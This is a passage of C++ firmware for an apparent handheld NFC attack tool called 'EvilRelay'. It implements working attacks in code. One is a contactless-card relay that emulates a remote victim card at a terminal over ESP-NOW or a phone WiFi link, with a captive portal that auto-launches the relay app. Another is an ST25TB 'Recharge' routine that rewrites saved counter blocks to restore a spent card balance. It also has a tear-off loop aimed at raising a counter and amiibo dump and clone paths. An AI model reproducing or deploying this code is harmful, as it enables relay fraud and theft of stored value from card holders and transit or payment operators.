  // profile table, for end-to-end ESP-NOW relay validation against B. V1 serial_
  // vcard_A (ino:51904) + the HAT-less VirtCard path (ino:53015). '.' cycles profile.
  Tick relayVirtCardA(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    if (!rly_begin()) { relayNoRadio(ctx); state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
    int vprof = 0;
    uint8_t ident[80]; int ii = vcard_ident(vprof, ident);
    unsigned long last_ident = 0; int served = 0; bool run = true; int dServed = -1, dVprof = -1;  // repaint on change -> no idle flicker
    uint8_t lastreq[16]; int lastreq_len = 0;
    while (run) {
      if (millis() - last_ident > 400) { rly_send(RLY_T_IDENT, 0, ident, ii); last_ident = millis(); }
      if (rly_req_ready) {
        uint8_t sq = rly_req_seq;
        lastreq_len = rly_req_len < 16 ? rly_req_len : 16; memcpy(lastreq, rly_req, lastreq_len);
        rly_req_ready = false;
        uint8_t resp[600]; int rlen = vcard_response(vprof, rly_req, rly_req_len, resp);
        rly_send(RLY_T_RESP, sq, resp, rlen); served++;
      }
      char k = board().input->nextChar();
      if (k == '.') { vprof = (vprof + 1) % VC_NPROF; ii = vcard_ident(vprof, ident); last_ident = 0; served = 0; lastreq_len = 0; }
      if (served != dServed || vprof != dVprof) { dServed = served; dVprof = vprof;
        d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
        d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "VirtCard A (noHAT)");
        char l[48]; snprintf(l, sizeof l, "Profile: %s", vcard_name(vprof));
        d.setText(color::Yellow, color::Black, 1.0f); d.text(4, 22, l);
        d.setText(color::White, color::Black, 1.0f); d.text(4, 38, "Tunnel: ESP-NOW ch1");
        snprintf(l, sizeof l, "APDUs served: %d", served);
        d.setText(color::Cyan, color::Black, 1.0f); d.text(4, 54, l);
        d.setText(color::Green, color::Black, 1.0f); d.text(4, 70, "Last REQ:");
        if (lastreq_len > 0) {
          String s; char bb[4]; for (int i = 0; i < lastreq_len; i++) { snprintf(bb, sizeof bb, "%02X ", lastreq[i]); s += bb; }
          d.setText(color::White, color::Black, 1.0f); d.text(4, 84, s.c_str());
        } else { d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, 84, "(waiting B)"); }
        d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, ".=profile  BACK=stop"); d.flush();
      }
      board().input->update();
      if (board().input->next() == Nav::BACK) run = false;
      delay(2);
    }
    rly_end();
    state_ = MENU; dirty_ = true;
    return Tick::CONTINUE;
  }

  // APK transport: Relay Emul (B) over WiFi + a phone (NFC reader). V1 ino:54455.
  // The Cardputer = SoftAP + TCP server + emulates to the terminal; the phone reads the
  // real card and relays the APDUs over WiFi. Reuses emul_* + relay_service_iblock over
  // the SAME rly_* reassembly/dispatch the ESP-NOW path uses — fed here by wifi_rx_task
  // instead of rly_on_recv (rly_transport==1 routes rly_send to the TCP link). The AP +
  // server stay up until BACK: a phone disconnect loops back to waiting for a reconnect
  // (next tap / APK reconnect). WiFi is brought up through the V2 RadioArbiter.
  Tick relayEmulApk(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    radio().acquire(Radio::WIFI);
    WiFi.mode(WIFI_AP); WiFi.softAP("EvilRelay", "evilrelay1234");
    IPAddress apip = WiFi.softAPIP();
    WiFiServer server(5566); server.begin();
    bool cancelled = false;
    // TCP RX task started once: it idles while no client is connected and automatically
    // follows the current rly_tcp from one session to the next.
    rly_transport = 1; rly_ident_ready = rly_req_ready = rly_resp_ready = false;
    wifi_rx_run = true;
    xTaskCreatePinnedToCore(wifi_rx_task, "wifirx", 4096, NULL, 1, NULL, 0);

    // "App-opener" portal + fake-internet. DNS -> 192.168.4.1 and HTTP :80 (V1 ino:54472):
    //  - while the APK is not connected to 5566: serve a PORTAL PAGE (non-204) so the OS
    //    sign-in popup fires and tries to launch com.evil.relay;
    //  - once the APK is connected: answer 204/connectivity so the network is "validated"
    //    and Android stops offering to switch to mobile data.
    WiFiServer captive(80); captive.begin();
    DNSServer  dns; dns.start(53, "*", apip);
    bool relay_live = false;
    auto serveCaptive = [&]() {
      dns.processNextRequest();
      WiFiClient hc = captive.available();
      if (!hc) return;
      String line = rly_httpReadLine(hc, 200); line.trim();
      int s1 = line.indexOf(' '); int s2 = line.indexOf(' ', s1 + 1);
      String uri = (s1 > 0 && s2 > s1) ? line.substring(s1 + 1, s2) : "";
      Serial.printf("[APK] captive HTTP GET %s (relay_live=%d)\n", uri.c_str(), (int)relay_live);
      if (relay_live) {                       // APK connected -> validate the network
        String r = rly_connectivityResponse(uri);
        if (r.length() == 0) r = "HTTP/1.1 204 No Content\r\nConnection: close\r\n\r\n";
        hc.print(r);
      } else {                                // otherwise -> page that launches the app
        static const char* PBODY =
          "<!doctype html><html><head><meta name=viewport content=\"width=device-width,initial-scale=1\">"
          "<title>EvilRelay</title></head><body style=\"background:#111;color:#eee;font-family:sans-serif;text-align:center;padding-top:40px\">"
          "<h2>EvilRelay</h2><p>Opening the app...</p>"
          "<a href=\"evilrelay://relay\" style=\"display:inline-block;margin-top:20px;padding:14px 28px;background:#c0392b;color:#fff;border-radius:8px;text-decoration:none;font-size:18px\">Open EvilRelay</a>"
          "<script>setTimeout(function(){try{window.location.href='evilrelay://relay';}catch(e){}},300);</script>"
          "</body></html>";
        int blen = strlen(PBODY);
        // no-store: the captive-portal WebView caches the probe page aggressively.
        hc.printf("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Length: %d\r\nConnection: close\r\n\r\n", blen);
        hc.print(PBODY);
      }
      hc.flush(); hc.stop();
    };

    while (!cancelled) {
      relay_live = false;   // new session -> present the portal again until reconnect
      // [A] wait for a phone connection (the AP stays up)
      unsigned long wd = 0; int lastSta = -2;   // -2 forces the first paint
      while (!rly_tcp.connected() && !cancelled) {
        WiFiClient c = server.available();
        if (c) { rly_tcp = c; rly_tcp.setNoDelay(true); relay_live = true;
                 Serial.printf("[APK] TCP client connected on :5566 from %s\n", c.remoteIP().toString().c_str()); break; }
        serveCaptive();
        board().input->update();
        if (board().input->next() == Nav::BACK) { cancelled = true; break; }
        if (millis() - wd > 300) { wd = millis();
          int sta = WiFi.softAPgetStationNum();   // phone(s) associated (even with the app closed)
          if (sta != lastSta) { lastSta = sta;    // repaint only when the phone count changes -> no idle flicker (unbuffered panel)
          d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
          d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Relay Emul (APK)");
          d.setText(color::Yellow, color::Black, 1.0f); d.text(6, 24, "AP: EvilRelay");
          d.text(6, 38, "pass: evilrelay1234");
          char l[48]; snprintf(l, sizeof l, "%s : 5566", apip.toString().c_str());
          d.setText(color::White, color::Black, 1.0f); d.text(6, 54, l);
          if (sta > 0) { snprintf(l, sizeof l, "WiFi: %d connected", sta); d.setText(color::Green, color::Black, 1.0f); d.text(6, 74, l); }
          else         { d.setText(color::DarkGray, color::Black, 1.0f); d.text(6, 74, "WiFi: no phone"); }
          d.setText(color::Cyan, color::Black, 1.0f); d.text(6, 90, "App: closed (waiting...)");
          d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=stop"); d.flush();
          }
        }
        delay(10);
      }
      if (cancelled) break;

      // new client -> fresh session state
      rly_ident_ready = rly_req_ready = rly_resp_ready = false;

      // [B] wait for the IDENT (card placed on the phone) or a disconnect
      Serial.println("[APK] entering [B]: connected, waiting IDENT (tap card on phone)...");
      // Static screen -> paint ONCE (no periodic repaint = no idle flicker on the unbuffered panel).
      d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
      d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Relay Emul (APK)");
      d.setText(color::Green, color::Black, 1.0f); d.text(6, 30, "App open - connected");
      d.setText(color::Yellow, color::Black, 1.0f); d.text(6, 50, "Tap a card on the phone");
      d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=stop"); d.flush();
      while (!rly_ident_ready && rly_tcp.connected() && !cancelled) {
        serveCaptive();
        board().input->update();
        if (board().input->next() == Nav::BACK) { cancelled = true; break; }
        delay(10);
      }
      if (cancelled) break;
      if (!rly_tcp.connected()) { rly_tcp.stop(); continue; }   // phone left before a card -> wait again

      // [C] relay loop (stays active for several taps; exits on phone disconnect or BACK)
      if (rly_ident_ready) {
        emul_start(rly_uid, rly_uid_len, rly_atqa, rly_sak);
        rlog_begin();
        uint8_t ats_use[64]; int ats_use_len = nfc_build_emul_ats(ats_use);
        uint8_t cur_uid[10]; uint8_t cur_ulen = rly_uid_len; memcpy(cur_uid, rly_uid, rly_uid_len);
        uint8_t frame[320]; uint8_t seq = 0; int relayed = 0, wtx_sent = 0; uint8_t tgt_irq = 0;
        // repaint only when a shown value changes (no 200ms idle repaint = no flicker on the unbuffered panel)
        bool run = true, redraw = true;
        int dRelayed = -1, dWtx = -1, dConn = -1; uint8_t dIrq = 0xFF; unsigned long dRtt = ~0UL;
        while (run) {
          // re-arm if the phone swapped to another card (new IDENT over the same link)
          if (rly_ident_ready && (rly_uid_len != cur_ulen || memcmp(rly_uid, cur_uid, rly_uid_len) != 0)) {
            cur_ulen = rly_uid_len; memcpy(cur_uid, rly_uid, rly_uid_len);
            emul_start(rly_uid, rly_uid_len, rly_atqa, rly_sak);
            ats_use_len = nfc_build_emul_ats(ats_use); seq = 0; redraw = true;   // new UID -> force one repaint
            Serial.println("[APK-EMUL] identity changed -> re-armed");
          }
          uint8_t irq = 0; int n = emul_poll(frame, sizeof(frame), 100, &irq); tgt_irq |= irq;
          if (n > 0) {
            uint8_t pcb = frame[0];
            if (pcb == 0xE0) { g_reader_fsd = fsd_from_fsdi(n >= 2 ? (frame[1] >> 4) : 8); emul_tx(ats_use, ats_use_len); }
            else if (pcb == 0xC2) { uint8_t dd = 0xC2; emul_tx(&dd, 1); seq = 0; emul_start(rly_uid, rly_uid_len, rly_atqa, rly_sak); }  // DESELECT -> re-arm
            else if ((pcb & 0xE2) == 0x02) { relay_service_iblock(frame, n, &seq, &relayed, &wtx_sent); }
          }
          int conn = rly_tcp.connected() ? 1 : 0;
          if (redraw || relayed != dRelayed || wtx_sent != dWtx || tgt_irq != dIrq || g_last_rtt != dRtt || conn != dConn) {
            redraw = false; dRelayed = relayed; dWtx = wtx_sent; dIrq = tgt_irq; dRtt = g_last_rtt; dConn = conn;
            d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
            d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Relay Emul (APK)");
            String u = "Emul UID: "; char bb[4]; for (int i = 0; i < rly_uid_len && i < 10; i++) { snprintf(bb, sizeof bb, "%02X", rly_uid[i]); u += bb; }
            d.setText(color::Green, color::Black, 1.0f); d.text(4, 20, u.c_str());
            char l[48]; snprintf(l, sizeof l, "SAK %02X ATS %db", rly_sak, ats_use_len);
            d.setText(color::White, color::Black, 1.0f); d.text(4, 34, l);
            snprintf(l, sizeof l, "Field: %s", (tgt_irq & 0x80) ? "ON " : ((tgt_irq & 0x40) ? "off" : "-")); d.text(4, 48, l);
            snprintf(l, sizeof l, "Relayed:%d WTX:%d", relayed, wtx_sent);
            d.setText(color::Yellow, color::Black, 1.0f); d.text(4, 62, l);
            snprintf(l, sizeof l, "App:%s RTT %lums", rly_tcp.connected() ? "OK" : "NO", g_last_rtt);
            d.setText(color::Cyan, color::Black, 1.0f); d.text(4, 76, l);
            d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=stop"); d.flush();
          }
          board().input->update();
          if (board().input->next() == Nav::BACK) { run = false; cancelled = true; }
          if (!rly_tcp.connected()) run = false;   // phone disconnect -> leave the relay WITHOUT exiting (loop back)
        }
        emul_stop();
        rlog_flush_sd();
      }
      rly_tcp.stop();   // release the dead socket, loop back to [A] (AP + server stay up)
    }

    wifi_rx_run = false; delay(60);
    rly_transport = 0; rly_tcp.stop(); server.stop();
    dns.stop(); captive.stop();
    WiFi.softAPdisconnect(true);
    radio().release();                // arbiter brings the WiFi stack fully down
    cmd(NFC_CMD_STOP_ALL); nfcv_restore_isoa();
    state_ = MENU; dirty_ = true;
    return Tick::CONTINUE;
  }

  // ESP-NOW init failure splash (V1 "ESP-NOW init fail", ino:54710/54776/54859).
  void relayNoRadio(Context& ctx) {
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
    d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "NFC Relay/Emul");
    d.setText(color::Red, color::Black, 1.0f); d.text(10, 55, "ESP-NOW init fail");
    d.flush(); delay(1500);
  }

  // ST25TB (V1 st25tbMenu ino:52779): 8-item blocking menu over the vendored
  // st25tb:: driver — Read+Save, View dump, Recharge (auto), Restore ALL, Restore
  // counters 5-6, Write test blk7, Tear-off blk5, Info. caly_isob_begin/end wrap
  // the Type-B transactions; st25_save/st25_load use the global SD. BACK exits.
  Tick modeSt25(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    st25tb::Dump* dp = (st25tb::Dump*)malloc(sizeof(st25tb::Dump));
    if (!dp) { cmd(NFC_CMD_STOP_ALL); state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
    memset(dp, 0, sizeof(*dp)); bool have = false;

    auto header = [&](const char* t) { d.fillRect(0, 0, W, 16, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(6, 4, t); };
    auto footer = [&](const char* s) { d.fillRect(0, H - 14, W, 14, 0x0841); d.setText(0x5AEB, 0x0841, 1.0f); d.text(4, H - 12, s); };
    auto msg = [&](const char* l1, uint16_t c1, const char* l2) {
      d.clear(color::Black); header("ST25TB"); d.setText(c1, color::Black, 1.0f); d.text(8, 44, l1);
      if (l2) { d.setText(color::White, color::Black, 1.0f); d.text(8, 64, l2); } footer("BACK=menu"); d.flush(); };
    auto wait_key = [&]() { while (true) { board().input->update(); Nav n = board().input->next(); if (n == Nav::BACK || n == Nav::SELECT) return; delay(10); } };
    auto show_lines = [&](std::vector<String>& L) {
      int top = 0; const int vis = 6; bool rd = true;
      while (true) {
        if (rd) { d.clear(color::Black); header("ST25TB dump");
          for (int i = 0; i < vis && top + i < (int)L.size(); i++) { d.setText(color::White, color::Black, 1.0f); d.text(6, 20 + i * 16, L[top + i].c_str()); }
          footer(L.size() > (size_t)vis ? ";/. scroll BACK" : "BACK"); d.flush(); rd = false; }
        board().input->update(); Nav n = board().input->next();
        if (n == Nav::BACK) return;
        if (n == Nav::UP)   { if (top > 0) { top--; rd = true; } }
        if (n == Nav::DOWN) { if (top + vis < (int)L.size()) { top++; rd = true; } }
        delay(10);
      } };
    auto pick_file = [&]() -> String {
      std::vector<String> files; fs::File dir = storage().open("/evil/nfc", "r", false);
      if (dir) { for (fs::File e = dir.openNextFile(); e; e = dir.openNextFile()) { String nm = e.name(); e.close();
        if (nm.indexOf("st25tb_") >= 0 && nm.endsWith(".nfc")) files.push_back(nm); if (files.size() >= 40) break; } dir.close(); }
      if (files.empty()) { msg("No st25tb_*.nfc on SD", color::Yellow, "Read+Save first"); wait_key(); return String(); }
      int sel = 0, top = 0; const int vis = 7; bool rd = true;
      while (true) {
        if (rd) { d.clear(color::Black); header("Pick dump");
          if (sel < top) top = sel; if (sel >= top + vis) top = sel - vis + 1;
          for (int i = 0; i < vis && top + i < (int)files.size(); i++) { int idx = top + i, y = 19 + i * 14;
            if (idx == sel) { d.fillRect(0, y, W, 14, 0x0010); d.setText(color::Green, 0x0010, 1.0f); } else d.setText(color::White, color::Black, 1.0f);
            String fn = files[idx]; if (fn.length() > 32) fn = fn.substring(0, 32); d.text(6, y + 1, fn.c_str()); }
          footer(";/. ENT BACK"); d.flush(); rd = false; }
        board().input->update(); Nav n = board().input->next();
        if (n == Nav::BACK) return String();
        if (n == Nav::UP)   { sel = (sel - 1 + files.size()) % files.size(); rd = true; }
        if (n == Nav::DOWN) { sel = (sel + 1) % files.size(); rd = true; }
        if (n == Nav::SELECT) { String p = files[sel]; if (!p.startsWith("/")) p = "/evil/nfc/" + p; return p; }
        delay(10);
      } };

    auto act_read = [&]() {
      msg("Reading ST25TB...", color::Yellow, "place tag on reader");
      calypso::caly_isob_begin();
      have = st25tb::st25_dump(*dp);
      calypso::caly_isob_end();
      if (!have) { msg("No ST25TB tag.", color::Red, "Type B' not found"); wait_key(); return; }
      char p[80] = {0}; bool saved = st25tb::st25_save(*dp, p, sizeof p);
      std::vector<String> L; char b[40];
      String u = "UID "; for (int i = 0; i < 8; i++) { char h[4]; snprintf(h, 4, "%02X", dp->uid[i]); u += h; } L.push_back(u);
      snprintf(b, sizeof b, "Chip %02X   %d blocks", dp->chip, dp->nblk); L.push_back(b);
      if (dp->have_sys) { snprintf(b, sizeof b, "OTP %02X%02X%02X%02X %s", dp->sys[0], dp->sys[1], dp->sys[2], dp->sys[3], (dp->sys[0]==0xFF&&dp->sys[1]==0xFF) ? "(unlocked)" : ""); L.push_back(b); }
      L.push_back(saved ? "Saved /evil/nfc/:" : "SD save FAILED");
      if (saved) { const char* bn = strrchr(p, '/'); L.push_back(String(bn ? bn + 1 : p)); }
      show_lines(L); };
    auto act_view = [&]() {
      if (!have) { msg("No dump in memory.", color::Yellow, "Read+Save first"); wait_key(); return; }
      std::vector<String> L; char b[40];
      for (int i = 0; i < dp->nblk; i++) { snprintf(b, sizeof b, "%2d: %02X %02X %02X %02X%s", i, dp->blk[i][0], dp->blk[i][1], dp->blk[i][2], dp->blk[i][3], (i==5||i==6)?" <cnt":((i==15)?" <sig":"")); L.push_back(b); }
      if (dp->have_sys) { snprintf(b, sizeof b, "FF: %02X %02X %02X %02X <OTP", dp->sys[0], dp->sys[1], dp->sys[2], dp->sys[3]); L.push_back(b); }
      show_lines(L); };
    auto do_restore = [&](int from, int to, const char* title) {
      String path = pick_file(); if (path.length() == 0) return;
      st25tb::Dump* src = (st25tb::Dump*)malloc(sizeof(st25tb::Dump));
      if (!src) { msg("Out of memory.", color::Red, nullptr); wait_key(); return; }
      if (!st25tb::st25_load(path.c_str(), *src)) { free(src); msg("Load failed.", color::Red, nullptr); wait_key(); return; }
      msg(title, color::Yellow, "place TARGET card"); delay(600);
      calypso::caly_isob_begin();
      int nok = 0, nf = 0; bool ran = st25tb::st25_restore(*src, from, to, &nok, &nf);
      calypso::caly_isob_end(); free(src);
      std::vector<String> L; char b[40];
      if (!ran) { L.push_back("No target card."); }
      else { snprintf(b, sizeof b, "blocks %d..%d", from, to); L.push_back(b);
        snprintf(b, sizeof b, "%d written OK", nok); L.push_back(b);
        snprintf(b, sizeof b, "%d failed (RO/countdown)", nf); L.push_back(b);
        L.push_back(nf == 0 ? "RECHARGE OK" : "partial (see fails)"); }
      show_lines(L); };
    auto act_write_test = [&]() {
      msg("Write test: blk7...", color::Yellow, "place tag");
      calypso::caly_isob_begin();
      uint8_t chip; std::vector<String> L;
      if (st25tb::st25_select(&chip) > 0) {
        uint8_t bak[4]; st25tb::st25_read_block(7, bak);
        uint8_t test[4] = { 0xAA, 0xBB, 0xCC, 0xDD };
        bool w = st25tb::st25_write_block(7, test);
        bool rb = st25tb::st25_write_block(7, bak);
        st25tb::st25_completion();
        char b[40]; snprintf(b, sizeof b, "blk7 was %02X%02X%02X%02X", bak[0], bak[1], bak[2], bak[3]); L.push_back(b);
        L.push_back(w ? "write AABBCCDD: OK" : "write: FAIL");
        L.push_back(rb ? "restored original: OK" : "restore: FAIL");
        L.push_back(w ? "=> card is REWRITABLE" : "=> blk7 not writable");
      } else L.push_back("No ST25TB tag.");
      calypso::caly_isob_end();
      show_lines(L); };
    auto act_recharge = [&]() {
      msg("Recharge: reading card...", color::Yellow, "place YOUR card");
      st25tb::Dump* dd = (st25tb::Dump*)malloc(sizeof(st25tb::Dump));
      if (!dd) { msg("Out of memory.", color::Red, nullptr); wait_key(); return; }
      calypso::caly_isob_begin();
      bool okr = st25tb::st25_dump(*dd);
      calypso::caly_isob_end();
      if (!okr) { free(dd); msg("No ST25TB card.", color::Red, nullptr); wait_key(); return; }
      char path[80]; st25tb::st25_path(*dd, path, sizeof path);
      if (!st25tb::st25_load(path, *dd)) { free(dd);
        std::vector<String> L; L.push_back("No saved snapshot for this");
        L.push_back("card. Do Read+Save at FULL");
        L.push_back("balance first, then Recharge.");
        char b[48]; snprintf(b, sizeof b, "want: %s", path); L.push_back(b);
        show_lines(L); return; }
      calypso::caly_isob_begin();
      uint8_t chip; std::vector<String> L;
      if (st25tb::st25_select(&chip) > 0) {
        const int rb[3] = { 5, 6, 15 }; int nok = 0, nf = 0;
        for (int k = 0; k < 3; k++) { int b = rb[k]; if (b >= dd->nblk) continue;
          bool w = st25tb::st25_write_block((uint8_t)b, dd->blk[b]);
          char line[40]; snprintf(line, sizeof line, "blk%d <- %02X%02X%02X%02X %s", b, dd->blk[b][0], dd->blk[b][1], dd->blk[b][2], dd->blk[b][3], w ? "OK" : "FAIL");
          L.push_back(line); if (w) nok++; else nf++; }
        st25tb::st25_completion();
        L.insert(L.begin(), nf == 0 ? String("RECHARGED (5/6/15 OK)") : String("partial (see FAIL = countdown?)"));
      } else L.push_back("card lost");
      calypso::caly_isob_end(); free(dd);
      show_lines(L); };
    auto act_tear = [&]() {
      msg("Tear-off blk5...", color::Yellow, "hold card still ~1s");
      calypso::caly_isob_begin();
      uint8_t chip, orig[4]; std::vector<String> L; bool hit = false;
      if (st25tb::st25_select(&chip) > 0) {
        st25tb::st25_read_block(5, orig); st25tb::st25_completion();
        uint32_t oLE = st25tb::st25_u32le(orig), oBE = st25tb::st25_u32be(orig);
        char b[40]; snprintf(b, sizeof b, "orig %02X%02X%02X%02X", orig[0], orig[1], orig[2], orig[3]); L.push_back(b);
        for (uint32_t du = 100; du <= 3000 && !hit; du += 100) {
          uint8_t out[4]; if (!st25tb::st25_tear_once(5, orig, du, out)) continue;
          uint32_t LE = st25tb::st25_u32le(out), BE = st25tb::st25_u32be(out);
          bool changed = memcmp(out, orig, 4) != 0, higher = (LE > oLE) || (BE > oBE);
          if (changed) { snprintf(b, sizeof b, "%luus %02X%02X%02X%02X%s", (unsigned long)du, out[0], out[1], out[2], out[3], higher ? " HIGH!" : ""); L.push_back(b); }
          if (higher) hit = true; else if (changed) { memcpy(orig, out, 4); oLE = LE; oBE = BE; }
        }
        L.insert(L.begin(), hit ? String("TEAR HIT (higher!)") : String("no increase (serial = finer)"));
      } else L.push_back("no card");
      calypso::caly_isob_end();
      show_lines(L); };

    const int lineH = 17, listY = 19, N = 8;
    const int maxVis = (H - listY - 14) / lineH;
    int sel = 0, start = 0; bool draw = true;
    while (true) {
      if (draw) {
        const char* items[N] = { "Read + Save (SD)", "View dump", "Recharge card (auto)", "Restore ALL (from SD)", "Restore counters 5-6", "Write test (blk7)", "Tear-off blk5 (exp)", "Info / emulation" };
        if (sel < start) start = sel; if (sel >= start + maxVis) start = sel - maxVis + 1;
        d.clear(color::Black); header("ST25TB");
        for (int i = 0; i < maxVis && (start + i) < N; i++) { int idx = start + i, y = listY + i * lineH;
          if (idx == sel) { d.fillRect(0, y, W, lineH, 0x0010); d.setText(color::Green, 0x0010, 1.0f); } else d.setText(color::White, color::Black, 1.0f);
          d.text(10, y + 2, items[idx]); }
        footer(";/. ENT  BACK=exit"); d.flush(); draw = false;
      }
      board().input->update(); Nav n = board().input->next();
      if (n == Nav::BACK) break;
      if (n == Nav::UP)   { sel = (sel - 1 + N) % N; draw = true; }
      if (n == Nav::DOWN) { sel = (sel + 1) % N; draw = true; }
      if (n == Nav::SELECT) {
        if (sel == 0) act_read();
        else if (sel == 1) act_view();
        else if (sel == 2) act_recharge();
        else if (sel == 3) do_restore(0, 127, "Restore ALL blocks");
        else if (sel == 4) do_restore(5, 6, "Restore counters 5-6");
        else if (sel == 5) act_write_test();
        else if (sel == 6) act_tear();
        else { std::vector<String> L; L.push_back("ST25TB = Type B' memory.");
               L.push_back("Read/write OK via HAT.");
               L.push_back("Emulation NOT possible:");
               L.push_back("ST25R3916 listens NFC-A/F");
               L.push_back("only, not Type B. Recharge");
               L.push_back("= write real card (restore)."); show_lines(L); }
        draw = true;
      }
      delay(10);
    }
    calypso::caly_isob_end();
    free(dp);
    cmd(NFC_CMD_STOP_ALL); nfcv_restore_isoa();
    state_ = MENU; dirty_ = true; return Tick::CONTINUE;
  }

  // Amiibo (NTAG215): V2 read/dump of a physical tag PLUS V1 nfc_amiibo_ui
  // (ino:52079) emulate + clone from a saved dump. Top menu picks between the
  // read/dump path (kept from V2) and the file-based emulate/clone path.
  // Read-tag -> dump: activate, read 135 pages, show UID + figure ID, save SD.
  void amiiboReadDump(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
    d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Amiibo (NTAG215)");
    d.setText(color::Yellow, color::Black, 1.0f); d.text(30, 55, "Place amiibo..."); d.flush();
    CardInfo c = {};
    while (!c.valid) {
      board().input->update(); if (board().input->next() == Nav::BACK) return;
      c = activate(); if (!c.valid) delay(120);
    }
    if (!ulBuf_) return;
    int pages = ul_read_pages(ulBuf_, 135);
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
    d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Amiibo (NTAG215)");
    char l[52];
    if (pages >= 135) {
      uint8_t uid[7] = { ulBuf_[0], ulBuf_[1], ulBuf_[2], ulBuf_[4], ulBuf_[5], ulBuf_[6], ulBuf_[7] };
      String u = "UID: "; char bb[4]; for (int i = 0; i < 7; i++) { snprintf(bb, sizeof bb, "%02X", uid[i]); u += bb; }
      d.setText(color::Green, color::Black, 1.0f); d.text(6, 20, u.c_str());
      const uint8_t* id = ulBuf_ + 84;
      snprintf(l, sizeof l, "ID:%02X%02X%02X%02X%02X%02X%02X%02X", id[0], id[1], id[2], id[3], id[4], id[5], id[6], id[7]);
      d.setText(color::White, color::Black, 1.0f); d.text(6, 36, l);
      cmd(NFC_CMD_STOP_ALL);
      char path[52]; snprintf(path, sizeof path, "/evil/nfc/amiibo_%02X%02X%02X%02X.txt", uid[0], uid[1], uid[2], uid[3]);
      String hex; char hx[3]; for (int i = 0; i < 540; i++) { snprintf(hx, sizeof hx, "%02X", ulBuf_[i]); hex += hx; }
      bool ok = storage().writeText(path, hex.c_str());
      d.setText(color::Cyan, color::Black, 1.0f); d.text(6, 54, ok ? "540 B dumped to SD" : "540 B read (SD fail)");
    } else {
      snprintf(l, sizeof l, "Read %d pages (need 135)", pages);
      d.setText(color::Yellow, color::Black, 1.0f); d.text(6, 30, l);
    }
    d.setText(color::DarkGray, color::Black, 1.0f); d.text(6, H - 12, "any key"); d.flush();
    while (true) { board().input->update(); Nav n = board().input->next(); if (n == Nav::BACK || n == Nav::SELECT) break; delay(10); }
  }

  // File-based emulate / clone (V1 nfc_amiibo_ui ino:52079). Dumps live in
  // /evil/nfc/amiibo/ (.nfc or .bin). Emulate presents the NTAG215 in target
  // mode; Clone writes the 135 pages to a (magic) NTAG215.
  void amiiboFileUi(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    std::vector<String> files;
    { fs::File dir = storage().open("/evil/nfc/amiibo", "r", false);
      if (dir) { while (fs::File e = dir.openNextFile()) {
        if (!e.isDirectory()) { String nm = e.name();
          if (nm.endsWith(".nfc") || nm.endsWith(".bin")) files.push_back(String("/evil/nfc/amiibo/") + nm); }
        e.close(); if (files.size() >= 40) break; } dir.close(); } }
    if (files.empty()) {
      d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Amiibo");
      d.setText(color::Red, color::Black, 1.0f); d.text(8, 44, "No dumps found in");
      d.setText(color::White, color::Black, 1.0f); d.text(8, 60, "/evil/nfc/amiibo/");
      d.setText(0x8410, color::Black, 1.0f); d.text(8, 80, "Drop .nfc or .bin there");
      d.setText(0x5AEB, 0x0841, 1.0f); d.fillRect(0, H - 14, W, 14, 0x0841); d.text(4, H - 12, "BACK");
      d.flush();
      while (true) { board().input->update(); if (board().input->next() == Nav::BACK) break; delay(10); }
      return;
    }
    AmiiboTag* tag = (AmiiboTag*)malloc(sizeof(AmiiboTag));
    if (!tag) return;
    int sel = 0, top = 0; bool draw = true;
    while (true) {
      if (draw) {
        int lineH = 14, listY = 18, maxVis = (H - listY - 14) / lineH;
        if (sel < top) top = sel; if (sel >= top + maxVis) top = sel - maxVis + 1;
        d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
        d.setText(0xFC00, 0x0841, 1.0f); char hh[24]; snprintf(hh, sizeof hh, "Amiibo (%d)", (int)files.size()); d.text(2, 3, hh);
        for (int i = 0; i < maxVis && (top + i) < (int)files.size(); i++) { int idx = top + i, y = listY + i * lineH;
          if (idx == sel) { d.fillRect(0, y, W, lineH, 0x0010); d.setText(color::Green, 0x0010, 1.0f); } else d.setText(color::White, color::Black, 1.0f);
          String fn = files[idx].substring(files[idx].lastIndexOf('/') + 1); if (fn.length() > 30) fn = fn.substring(0, 30);
          d.text(4, y + 1, fn.c_str()); }
